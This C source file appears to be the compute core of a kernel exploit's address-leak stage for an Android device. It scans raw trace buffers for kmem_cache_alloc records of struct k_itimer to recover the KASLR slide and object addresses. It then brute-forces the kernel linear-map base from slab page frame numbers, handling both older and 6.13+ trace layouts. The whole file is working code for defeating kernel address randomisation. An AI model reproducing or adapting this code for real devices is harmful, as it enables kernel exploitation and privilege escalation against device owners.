/*
 * calib_core.c - pure-compute part of the calibration algorithm (no platform deps, host unit-testable)
 *
 * Corresponds to the python in the PC reference implementation:
 *   calib_scan_kitimer / calib_top_values  <- tools/slide_from_timers.py scans()
 *   calib_solve_lmap                        <- tools/solve_lmap.py solve loop
 */

#include <stdint.h>
#include <stdlib.h>
#include <string.h>

#include "calib.h"

/* Scan range of solve_lmap.py: PKJ110 DRAM starts at 0x80000000,
 * linear map base = PAGE_OFFSET - 0x80000000, must not start scanning from 0xFFFFFF8000000000 */
#ifndef SCAN_START
#define SCAN_START UINT64_C(0xFFFFFF7E00000000)
#endif
#ifndef LMAP_END
#define LMAP_END   UINT64_C(0xFFFFFF8C00000000)
#endif
#ifndef SCAN_STEP
#define SCAN_STEP  UINT64_C(0x200000)
#endif

/* 运行期几何：默认 4K 页 + 8K slab 块，由 calib_set_geometry() 覆盖 */
uint32_t CALIB_PAGE_SHIFT = 12;
uint64_t CALIB_SLAB_MASK = UINT64_C(0x1fff);

/* 最近一次扫描命中的记录布局：0=未命中，1=6.13+（带 __data_loc name），2=<=6.12 */
int calib_kmem_layout;

void calib_set_geometry(uint32_t page_shift, uint64_t slab_mask)
{
	if (page_shift >= 12 && page_shift <= 16)
		CALIB_PAGE_SHIFT = page_shift;
	if (slab_mask)
		CALIB_SLAB_MASK = slab_mask;
}

static uint64_t rd_u64(const uint8_t *p)
{
	uint64_t v = 0;
	memcpy(&v, p, 8);
	return v;
}

static int cmp_u64(const void *a, const void *b)
{
	uint64_t x = *(const uint64_t *)a;
	uint64_t y = *(const uint64_t *)b;
	return (x > y) - (x < y);
}

static int cmp_run(const void *a, const void *b)
{
	const struct calib_run *x = a;
	const struct calib_run *y = b;
	if (x->count != y->count)
		return (int)((int64_t)y->count - (int64_t)x->count);
	return (x->value > y->value) - (x->value < y->value);
}

/*
 * 判断下标 k 处的字节对是否是 6.13+ 记录里的 __data_loc char[] name。
 *
 * 记录布局（k 锚定 bytes_req）：
 *   记录起点 rec = k - 0x20
 *   rec+0x18 = name 的 __data_loc：低 16 位是字符串相对 rec 的偏移，
 *              高 16 位是长度（含结尾 NUL）；rec+0x1c 起是未初始化填充，
 *              所以只能按 32 位读，绝不能读成 u64。
 *   rec+0x3d = cache 名本体（实测 6.18 的 trace_event_raw_event_kmem_cache_alloc：
 *              `orr w8, w8, w26, lsl#16` / `str w8, [x0,#0x18]` / `add x22, x0, #0x3d`）
 *
 * 判据是"记录里真的能读出一个长度对得上、全可打印、以 NUL 结尾的 cache 名"。
 * 旧布局下 k-8 是对象指针，低 32 位最低也在 0x80000000 量级，长度字段必然
 * 远超上限，所以这个判据对 <=6.12 的记录不会误命中。
 * 不看内核版本号：厂商会回移或拆分字段，版本号不可靠，只有记录本身可靠。
 */
static int rec_name_ok(const uint8_t *d, size_t n, size_t k)
{
	uint32_t loc;
	size_t off, len, base, j;

	if (k < 0x20 || k + 8 > n)
		return 0;
	memcpy(&loc, d + (k - 0x8), sizeof(loc));
	off = loc & 0xFFFF;
	len = loc >> 16;
	/* off 必须落在固定字段之后，len 是 cache 名长度 + 1 */
	if (!loc || len < 2 || len > 64 || off < 0x20 || off > 0x100)
		return 0;
	base = (k - 0x20) + off;
	if (base + len > n)
		return 0;
	for (j = 0; j + 1 < len; j++)
		if (d[base + j] < 0x20 || d[base + j] > 0x7E)
			return 0;
	return d[base + len - 1] == 0;
}

/*
 * Scan raw trace for kmem_cache_alloc records (layout matches slide_from_timers.py):
 *   [k-16] = call site
 *   [k-8]  = allocated object virtual address ptr
 *   [k]    = bytes_req
 *   [k+8]  = bytes_alloc
 *
 * 6.13+ 的 kmem_cache_alloc 事件在 ptr 与 bytes_req 之间插入了一个
 * __data_loc char[] name 字段（记录 rec+0x18），于是变成：
 *   [k-24] = call site
 *   [k-16] = ptr
 *   [k-8]  = name 的 __data_loc（不是指针）
 *   [k]    = bytes_req
 *   [k+8]  = bytes_alloc
 * k 仍然是 bytes_req 的位置，req==alloc 的判据不变。
 *
 * 布局由 rec_name_ok() 的证据决定，而不是内核版本号：能读出一个合法的
 * cache 名就是新布局，否则按旧布局校验指针。这样 6.13+ 的字段被厂商回移、
 * 或老内核被回移了该字段，都能正确处理。
 * A record matches when req == alloc == sizes[si] for some candidate si (the original
 * req==alloc invariant is preserved, only widened from a single hardcoded size to the union
 * of candidate sizes passed in). ptr must start with 0xFFFF and be 8-byte aligned;
 * site must start with 0xFFFF. When filter_site=1, additionally require site == site_link
 * (calib_b filters with the already-solved slide, matching solve_lmap.py).
 *
 * sizes/n_sizes: candidate set of sizeof(struct k_itimer). If NULL or empty, a built-in
 * default set {0x108,0x100,0x110,0x118} is used so host unit tests stay runnable.
 * want_site=1 collects call sites, otherwise object virtual addresses. Returns a malloc'd array.
 */
uint64_t *calib_scan_kitimer(const uint8_t *d, size_t n, uint64_t site_link,
			     int want_site, int filter_site,
			     const uint64_t *sizes, size_t n_sizes, size_t *out_n)
{
	size_t cap = 4096, cnt = 0;
	uint64_t *out = malloc(cap * sizeof(*out));
	size_t k;

	*out_n = 0;
	if (!out)
		return NULL;

	/* default candidate k_itimer sizes (non-empty, host unit-testable) */
	static const uint64_t DEFAULT_SIZES[] = {0x108, 0x100, 0x110, 0x118};
	if (!sizes || n_sizes == 0) {
		sizes = DEFAULT_SIZES;
		n_sizes = sizeof(DEFAULT_SIZES) / sizeof(DEFAULT_SIZES[0]);
	}

	for (k = 32; k + 16 < n; k++) {
		uint64_t req, alloc, ptr, site;
		size_t si;
		int match = 0, layout;
		req = rd_u64(d + k);
		alloc = rd_u64(d + k + 8);
		/* match any candidate k_itimer size (req==alloc invariant kept) */
		for (si = 0; si < n_sizes; si++) {
			if (req == sizes[si] && alloc == sizes[si]) {
				match = 1;
				break;
			}
		}
		if (!match)
			continue;
		if (rec_name_ok(d, n, k)) {
			/* 6.13+：k-8 是 __data_loc name，ptr 与 call site 各往前挪 8 字节 */
			ptr = rd_u64(d + k - 16);
			site = rd_u64(d + k - 24);
			layout = 1;
		} else {
			/* <=6.12：k-8 就是对象指针 */
			ptr = rd_u64(d + k - 8);
			site = rd_u64(d + k - 16);
			layout = 2;
		}
		if ((ptr >> 48) != 0xFFFF || (ptr & 7) || (site >> 48) != 0xFFFF)
			continue;
		if (filter_site && site != site_link)
			continue;
		calib_kmem_layout = layout;
		if (cnt == cap) {
			uint64_t *p = realloc(out, (cap * 2) * sizeof(*out));
			if (!p)
				break;
			cap *= 2;
			out = p;
		}
		out[cnt++] = want_site ? site : ptr;
	}
	*out_n = cnt;
	return out;
}

/* count the most frequent values (descending), return the number written */
size_t calib_top_values(uint64_t *arr, size_t n, struct calib_run *out,
			size_t out_cap)
{
	size_t i, m = 0;
	if (!n || !arr)
		return 0;
	qsort(arr, n, sizeof(*arr), cmp_u64);
	for (i = 0; i < n;) {
		size_t j = i + 1;
		while (j < n && arr[j] == arr[i])
			j++;
		if (m < out_cap) {
			out[m].value = arr[i];
			out[m].count = (int)(j - i);
			m++;
		}
		i = j;
	}
	qsort(out, m, sizeof(*out), cmp_run);
	return m;
}

/* binary search over a sorted PFN set (replaces Python's set lookup) */
static int pfn_in(const uint64_t *set, size_t n, uint64_t v)
{
	size_t lo = 0, hi = n;
	while (lo < hi) {
		size_t mid = (lo + hi) / 2;
		if (set[mid] == v)
			return 1;
		if (set[mid] < v)
			lo = mid + 1;
		else
			hi = mid;
	}
	return 0;
}

/*
 * Scan candidate linear map bases L (2MiB steps); the correct L makes every slab page
 * derived PFN land in the order-1 allocation set. Returns the L with the most hits.
 */
uint64_t calib_solve_lmap(const uint64_t *pages, size_t n_pages,
			  const uint64_t *pfns, size_t n_pfns,
			  uint64_t *best_score)
{
	uint64_t L;
	uint64_t best_base = 0;
	uint64_t best = 0;

	*best_score = 0;
	if (!n_pages || !n_pfns)
		return 0;
	for (L = SCAN_START; L < LMAP_END; L += SCAN_STEP) {
		uint64_t score = 0;
		size_t p;
		int bad = 0;
		for (p = 0; p < n_pages; p++) {
			if (pages[p] < L) {
				bad = 1;
				break;
			}
			if (pfn_in(pfns, n_pfns, (pages[p] - L) >> CALIB_PAGE_SHIFT))
				score++;
		}
		if (bad)
			continue;
		if (score > best) {
			best = score;
			best_base = L;
		}
	}
	*best_score = best;
	return best_base;
}

/* convert object virtual addresses into deduplicated slab pages (order-1 = 8KB, so 8K aligned) */
size_t calib_pages_from_ptrs(uint64_t *ptrs, size_t n_ptrs, uint64_t *pages)
{
	size_t n = 0, i, j;
	if (!n_ptrs)
		return 0;
	qsort(ptrs, n_ptrs, sizeof(*ptrs), cmp_u64);
	for (i = 0; i < n_ptrs;) {
		size_t k = i + 1;
		while (k < n_ptrs && ptrs[k] == ptrs[i])
			k++;
		pages[n++] = ptrs[i] & ~CALIB_SLAB_MASK;
		i = k;
	}
	qsort(pages, n, sizeof(*pages), cmp_u64);
	j = 0;
	for (i = 0; i < n; i++) {
		if (j == 0 || pages[j - 1] != pages[i])
			pages[j++] = pages[i];
	}
	return j;
}
